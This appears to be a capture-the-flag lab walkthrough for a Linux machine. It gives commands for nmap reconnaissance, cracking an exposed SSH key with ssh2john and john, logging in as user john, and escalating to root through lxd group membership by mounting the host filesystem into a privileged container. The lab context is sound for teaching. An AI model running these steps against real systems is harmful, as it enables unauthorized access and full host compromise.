1. perform reconnaisance using nmap
![[nmapscan 1.png]]
i was able to identify two ports open, **22, 80**. 
2. I visited the machine IP on  port 80 and found nothing. So i decided to find any directories and found a directory of interest **secret**
![[directoryfuzzing 1.png]]i visited the directory and found an ssh key. this will come in handy when accessing the machine via ssh
![[secret.png]]
click the secretKey and you will get the sshkey.
![[secretkey 1.png]]
copy the key and save it **id_rsa** in your computer.
after saving the key perform the following 
```
ssh2john id_rsa>idrsa

chmod 600 idrsa

john --wordlist=/usr/share/wordlists/rockyou.txt idrsa
```
after performing the above operations, you will be able to crack the ssh key and get the password for the key. 
3. next we will use the cracked password to gain access to the machine. But before that, we need the username. i found the username by inspecting the web site.
![[username.png]]
the username is john
```
ssh -i id_rsa john@[machine IP]
```
![[firstlogin.png]]
next was to find the user.txt flag
![[userflag 1.png]]
4. **privilege escalation** to find the root.txt. after using linpeas.sh, i found that user **john** is a member of **lxd** group. this will help us elevate to root by creating a container.
![[lxd.png]]
we will use a tool called build alpine to create the container which we will use to escalate using. install and make build alpine executable and then run **./build-alpine** in you machine by performing the following steps.
```
cd /tmp

wget https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine

chmod +x build-alpine

./build-alpine
```
after running **./build-alpine**, there will be a compressed gzip file. 
![[buildalpine.png]]
This file will help to create a container in our target machine, therefore we need to transfer it to the target machine. in the folder where it is located, open a python server
```
python3 -m http.server
```
![[python.png]]and then on the target machine use wget to transfer the compressed file to the target.
![[wget 1.png]]
Lets start to escalate now!!
perform the following steps on the target machine in the order i have listed them to create a container.
```
lxc image import alpine*.tar.gz --alias myimage

lxc init myimage mycontainer -c security.privileged=true

lxc config device add mycontainer mydevice disk source=/ path=/mnt/root 
recursive=true

lxc start mycontainer

lxc exec mycontainer /bin/sh
```
after following the steps, you should be root.
go to the specified path "**/mnt/root**"
![[cd.png]]
get the root.txt flag.
![[ro.png]]
